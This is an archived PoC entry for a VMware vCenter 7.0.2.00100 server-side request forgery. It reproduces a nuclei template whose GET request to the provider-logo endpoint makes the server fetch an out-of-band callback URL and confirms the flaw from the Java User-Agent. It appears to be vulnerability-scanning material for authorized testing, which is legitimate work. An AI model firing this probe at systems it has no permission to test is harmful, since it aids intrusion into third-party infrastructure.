---
title: 'vmware-vcenter-ssrf: VMware vCenter - Server-Side Request Forgery/Local File Inclusion/Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: vmware
product: VMware vCenter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-vcenter-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/wBqLlTGt9EVoD3k5wWhQ63y9PzsSc9XgxkPI09D-YAyUkoPKaIXbhmn9-T36yUV9ybQORU6kpQEVsEbVG8Ya0rY7miJP39zb3etzFP7ySe4Be4sXLdNi1D1s5MA3A84ZzrltTQ83hAbmIo_dHXsMEOmiUUJbPKo
references:
- https://www.sentinelone.com/vulnerability-database/cve-2021-22049/
- https://www.tenable.com/plugins/nessus/164351
- https://hivepro.com/threat-advisory/vmware-patches-ssrf-and-arbitrary-file-read-vulnerabilities-in-vcenter-server/
- https://www.rapid7.com/db/vulnerabilities/vmsa-2021-0020-cve-2021-21993-vcenter/
- https://www.reddit.com/r/vmware/comments/r7d9q7/vmware_vcenter_earlier_versions_70200100_has/
- https://www.exploit-db.com/exploits/52406
- https://support.broadcom.com/web/ecx/support-content-notification/-/external/content/SecurityAdvisories/0/23634
- https://www.securityweek.com/vmware-patches-file-read-ssrf-vulnerabilities-vcenter-server/
- https://securityaffairs.com/124973/security/vmware-ssrf-vcenter-server.html
- https://www.tenable.com/plugins/nessus/163100
- https://s4e.io/tools/vmware-vcenter-local-file-inclusion-scanner
- https://vulners.com/nuclei/NUCLEI:CVE-2021-21973
- https://www.lansweeper.com/resources/report/security-software/vmware-vcenter-ssrf-vulnerability-audit/
- https://github.com/l0ggg/VMware_vCenter
- https://www.rapid7.com/db/vulnerabilities/vmsa-2021-0002-cve-2021-21973-vcenter/
---

# vmware-vcenter-ssrf: VMware vCenter - Server-Side Request Forgery/Local File Inclusion/Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wBqLlTGt9EVoD3k5wWhQ63y9PzsSc9XgxkPI09D-YAyUkoPKaIXbhmn9-T36yUV9ybQORU6kpQEVsEbVG8Ya0rY7miJP39zb3etzFP7ySe4Be4sXLdNi1D1s5MA3A84ZzrltTQ83hAbmIo_dHXsMEOmiUUJbPKo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VMware vCenter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMware vCenter 7.0.2.00100 is susceptible to multiple vulnerabilities including server-side request forgery, local file inclusion, and cross-site scripting.

## PoC

```yaml
id: vmware-vcenter-ssrf

info:
  name: VMware vCenter - Server-Side Request Forgery/Local File Inclusion/Cross-Site Scripting
  author: pdteam
  severity: critical
  description: VMware vCenter 7.0.2.00100 is susceptible to multiple vulnerabilities including server-side request forgery, local file inclusion, and cross-site scripting.
  reference:
    - https://github.com/l0ggg/VMware_vCenter
  classification:
    cwe-id: CWE-918
  metadata:
    max-request: 1
  tags: ssrf,lfi,xss,oast,vcenter,vmware,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/ui/vcav-bootstrap/rest/vcav-providers/provider-logo?url=https://{{interactsh-url}}"

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "http"

      - type: word
        part: interactsh_request
        words:
          - "User-Agent: Java"
# digest: 4b0a00483046022100c56d815aeb646639dcc18c086e3717fd817067c56000df3e756cebe49055004f022100860a462773173999314232ef9d4a50c2cedb8f5b49c6f86742de44506c5d43bf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vmware-vcenter-ssrf-vmware-vcenter-server-side-request-forgery-local-file-inclusion-cross.yaml`](../../pocs/2025/2025_vmware-vcenter-ssrf-vmware-vcenter-server-side-request-forgery-local-file-inclusion-cross.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-vcenter-ssrf.yaml
- https://www.sentinelone.com/vulnerability-database/cve-2021-22049/
- https://www.tenable.com/plugins/nessus/164351
- https://hivepro.com/threat-advisory/vmware-patches-ssrf-and-arbitrary-file-read-vulnerabilities-in-vcenter-server/
- https://www.rapid7.com/db/vulnerabilities/vmsa-2021-0020-cve-2021-21993-vcenter/
- https://www.reddit.com/r/vmware/comments/r7d9q7/vmware_vcenter_earlier_versions_70200100_has/
- https://www.exploit-db.com/exploits/52406
- https://support.broadcom.com/web/ecx/support-content-notification/-/external/content/SecurityAdvisories/0/23634
- https://www.securityweek.com/vmware-patches-file-read-ssrf-vulnerabilities-vcenter-server/
- https://securityaffairs.com/124973/security/vmware-ssrf-vcenter-server.html
- https://www.tenable.com/plugins/nessus/163100
- https://s4e.io/tools/vmware-vcenter-local-file-inclusion-scanner
- https://vulners.com/nuclei/NUCLEI:CVE-2021-21973
- https://www.lansweeper.com/resources/report/security-software/vmware-vcenter-ssrf-vulnerability-audit/
- https://github.com/l0ggg/VMware_vCenter
- https://www.rapid7.com/db/vulnerabilities/vmsa-2021-0002-cve-2021-21973-vcenter/
